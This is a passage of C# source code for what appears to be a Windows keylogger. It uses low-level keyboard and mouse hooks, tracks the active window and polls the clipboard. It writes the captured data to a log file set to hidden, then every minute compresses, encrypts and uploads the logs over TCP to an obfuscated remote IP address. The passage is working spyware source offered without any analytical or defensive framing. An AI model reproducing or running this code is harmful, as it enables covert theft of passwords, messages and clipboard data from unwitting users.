			return _CallNextHookEx(_keyboardHookID, nCode, wParam, lParam);
		}

		private static void FlushWord()
		{
			if (!string.IsNullOrEmpty(currentWord))
			{
				AddLog(new { type = "word", value = currentWord, time = DateTime.Now });
				currentWord = "";
			}
		}

		private static string GetCharFromKey(int vkCode)
		{
			bool shift = (_GetAsyncKeyState(0x10) & 0x8000) != 0;
			bool caps = Console.CapsLock;

			uint scanCode = _MapVirtualKey((uint)vkCode, 0);
			byte[] keyState = new byte[256];
			if (shift) keyState[0x10] = 0x80;

			var buffer = new StringBuilder(2);
			int result = _ToUnicode((uint)vkCode, scanCode, keyState, buffer, buffer.Capacity, 0);

			if (result > 0)
			{
				string ch = buffer.ToString();
				if (!shift && caps)
					ch = ch.ToUpper();
				return ch;
			}

			return "";
		}

		// ---------------- MOUSE CALLBACK ----------------

		[StructLayout(LayoutKind.Sequential)]
		public struct MSLLHOOKSTRUCT
		{
			public POINT pt;
			public uint mouseData;
			public uint flags;
			public uint time;
			public IntPtr dwExtra;
		}

		[StructLayout(LayoutKind.Sequential)]
		public struct POINT
		{
			public int x;
			public int y;
		}

		private static IntPtr MouseHookCallback(int nCode, IntPtr wParam, IntPtr lParam)
		{
			if (nCode >= 0)
			{
				MSLLHOOKSTRUCT data = Marshal.PtrToStructure<MSLLHOOKSTRUCT>(lParam);
				int x = data.pt.x;
				int y = data.pt.y;
				string msg = null;

				switch ((int)wParam)
				{
					case WM_LBUTTONDOWN:
						msg = $"Mouse Left @ ({x},{y})"; break;
					case WM_RBUTTONDOWN:
						msg = $"Mouse Right @ ({x},{y})"; break;
					case WM_MBUTTONDOWN:
						msg = $"Mouse Middle @ ({x},{y})"; break;
				}

				if (msg != null)
				{
					AddLog(new { type = "mouse", action = msg, x, y, time = DateTime.Now });
				}
			}
			return _CallNextHookEx(_mouseHookID, nCode, wParam, lParam);
		}

		// ---------------- ACTIVE WINDOW WATCHER ----------------
		private static void StartActiveWindowWatcher()
		{
			new Thread(() =>
			{
				while (true)
				{
					string info = GetActiveWindowInfo();
					if (info != lastApp)
					{
						lastApp = info;
						AddLog(new { type = "focus", app = info, time = DateTime.Now });
					}
					Thread.Sleep(200);
				}
			})
			{ IsBackground = true }.Start();
		}

		public static string GetActiveWindowInfo()
		{
			IntPtr handle = _GetForegroundWindow();
			uint pid;
			_GetWindowThreadProcessId(handle, out pid);

			string exe = "Unknown";
			IntPtr hProcess = _OpenProcess(0x1000, false, (int)pid);

			if (hProcess != IntPtr.Zero)
			{
				StringBuilder sbExe = new StringBuilder(1024);
				uint size = (uint)sbExe.Capacity;
				if (_QueryFullProcessImageName(hProcess, 0, sbExe, ref size))
				{
					exe = sbExe.ToString().Substring(sbExe.ToString().LastIndexOf('\\') + 1);
				}
				_CloseHandle(hProcess);
			}

			StringBuilder sbTitle = new StringBuilder(256);
			_GetWindowText(handle, sbTitle, 256);

			return $"{exe} - {sbTitle}";
		}

		// ---------------- LOGGING ----------------
		private static void AddLog(object item)
		{
			try
			{
				var props = item.GetType().GetProperties();
				string jsonLine = "{" + string.Join(",", props.Select(p => {
					var v = p.GetValue(item);

					if (p.Name.ToLower() == "time" && v is DateTime dt)
						return $"\"time\":\"{dt.ToString("yyyy-MM-ddTHH:mm:ss.fffffffK")}\"";

					if (v is int || v is long || v is bool)
						return $"\"{p.Name}\":{v.ToString().ToLower()}";

					string val = v?.ToString() ?? "";
					val = val.Replace("\\", "\\\\")   
							 .Replace("\"", "\\\"")   
							 .Replace("\r", "\\r")    
							 .Replace("\n", "\\n");   

					return $"\"{p.Name}\":\"{val}\"";
				})) + "}";
				Console.WriteLine(jsonLine);
				AddLog(jsonLine);
			}
			catch { }
		}
		private static void AddLog(string rawJson)
		{
			if (!rawJson.EndsWith("\n")) rawJson += "\n";

			lock (logBuffer)
			{
				IntPtr hFile = _CreateFile(LogFilePath, 0x0004, 1, IntPtr.Zero, 4, 0x80, IntPtr.Zero);
				if (hFile != (IntPtr)(-1))
				{
					byte[] buffer = Encoding.UTF8.GetBytes(rawJson);
					uint written;

					if (_WriteFile(hFile, buffer, (uint)buffer.Length, out written, IntPtr.Zero))
					{
						_CloseHandle(hFile);
						_SetFileAttributes(LogFilePath, 0x0002); 
					}
				}
			}
		}

		private static void StartLogUploader()
		{
			Task.Run(async () =>
			{
				while (true)
				{
					await Task.Delay(60000);

					if (_GetFileAttributes(LogFilePath) == 0xffffffff) continue;

					try
					{
						byte[] rawData = null;
						IntPtr hFile = _CreateFile(LogFilePath, 0x80000000 | 0x40000000, 0, IntPtr.Zero, 3, 0x80, IntPtr.Zero); // 3 = OPEN_EXISTING

						if (hFile != (IntPtr)(-1))
						{
							uint high;
							uint size = _GetFileSize(hFile, out high);
							if (size > 0)
							{
								rawData = new byte[size];
								uint read;
								if (_ReadFile(hFile, rawData, size, out read, IntPtr.Zero))
								{
									_SetFilePointer(hFile, 0, IntPtr.Zero, 0); 
									_SetEndOfFile(hFile);
								}
							}
							_CloseHandle(hFile);
						}

						if (rawData == null || rawData.Length == 0) continue;
						string content = Encoding.UTF8.GetString(rawData);
						string[] lines = content.Split(new[] { "\n", "\r" }, StringSplitOptions.RemoveEmptyEntries);

						string fullJson = "[" + string.Join(",", lines) + "]";
						byte[] compressed = GzipHelper.CompressString(fullJson);
						string encrypted = HybridEncryptor.EncryptForSending(compressed, KeyHelper.GetPublicKey());
						byte[] payload = Encoding.UTF8.GetBytes(encrypted);

						using TcpClient tcpClient = new TcpClient();
						var connectTask = tcpClient.ConnectAsync(DecryptXOR(ip_enc, 0x42), 5000);

						if (await Task.WhenAny(connectTask, Task.Delay(5000)) == connectTask && tcpClient.Connected)
						{
							try
							{
								using NetworkStream stream = tcpClient.GetStream();
								byte[] lengthPrefix = BitConverter.GetBytes(IPAddress.HostToNetworkOrder(payload.Length));
								await stream.WriteAsync(lengthPrefix, 0, lengthPrefix.Length);
								await stream.WriteAsync(payload, 0, payload.Length);

								byte[] ackBuffer = new byte[1];
								tcpClient.ReceiveTimeout = 5000;

								int bytesRead = 0;
								try
								{
									bytesRead = await stream.ReadAsync(ackBuffer, 0, 1);
								}
								catch { }

								if (bytesRead == 0 || ackBuffer[0] != 0x06)
								{
									foreach (var line in lines) AddLog(line);
								}
							}
							catch
							{
								foreach (var line in lines) AddLog(line);
							}
						}
						else
						{
							foreach (var line in lines) AddLog(line);
						}
					}
					
					catch {  }
				}
			});
		}

		private static void StartClipboardWatcher()
		{
			Thread clipboardThread = new Thread(() =>
			{
				while (true)
				{
					try
					{
						string currentText = GetClipboardText();

						if (!string.IsNullOrEmpty(currentText) && currentText != lastClipboardText)
						{
							lastClipboardText = currentText;
							AddLog(new
							{
								type = "clipboard",
								content = currentText,
								time = DateTime.Now,
								app = GetActiveWindowInfo()
							});
						}
					}
					catch { }

					Thread.Sleep(2000);
				}
			})
			{ IsBackground = true };

			clipboardThread.Start();
		}

		private static string GetClipboardText()
		{
			if (!_OpenClipboard(IntPtr.Zero)) return "";

			IntPtr hGlobal = _GetClipboardData(CF_UNICODETEXT);
			if (hGlobal == IntPtr.Zero)
			{
				_CloseClipboard();
				return "";
			}

			IntPtr lpstr = _GlobalLock(hGlobal);
			if (lpstr == IntPtr.Zero)
			{
				_CloseClipboard();
				return "";
			}

			string text = Marshal.PtrToStringUni(lpstr) ?? "";

			_GlobalUnlock(hGlobal);
			_CloseClipboard();

			return text;
		}





		[StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
		public struct STARTUPINFO
		{
			public int cb; public string lpReserved; public string lpDesktop; public string lpTitle;
			public int dwX; public int dwY; public int dwXSize; public int dwYSize;
			public int dwXCountChars; public int dwYCountChars; public int dwFillAttribute;
			public int dwFlags; public short wShowWindow; public short cbReserved2;
			public IntPtr lpReserved2; public IntPtr hStdInput; public IntPtr hStdOutput; public IntPtr hStdError;
		}

		[StructLayout(LayoutKind.Sequential)]
		public struct PROCESS_INFORMATION
		{
			public IntPtr hProcess; public IntPtr hThread; public int dwProcessId; public int dwThreadId;
		}
		public struct MSG
		{
			public IntPtr hwnd;
			public uint message;
			public IntPtr wParam;
			public IntPtr lParam;
			public uint time;
			public int pt_x;
			public int pt_y;
		}
	}
}
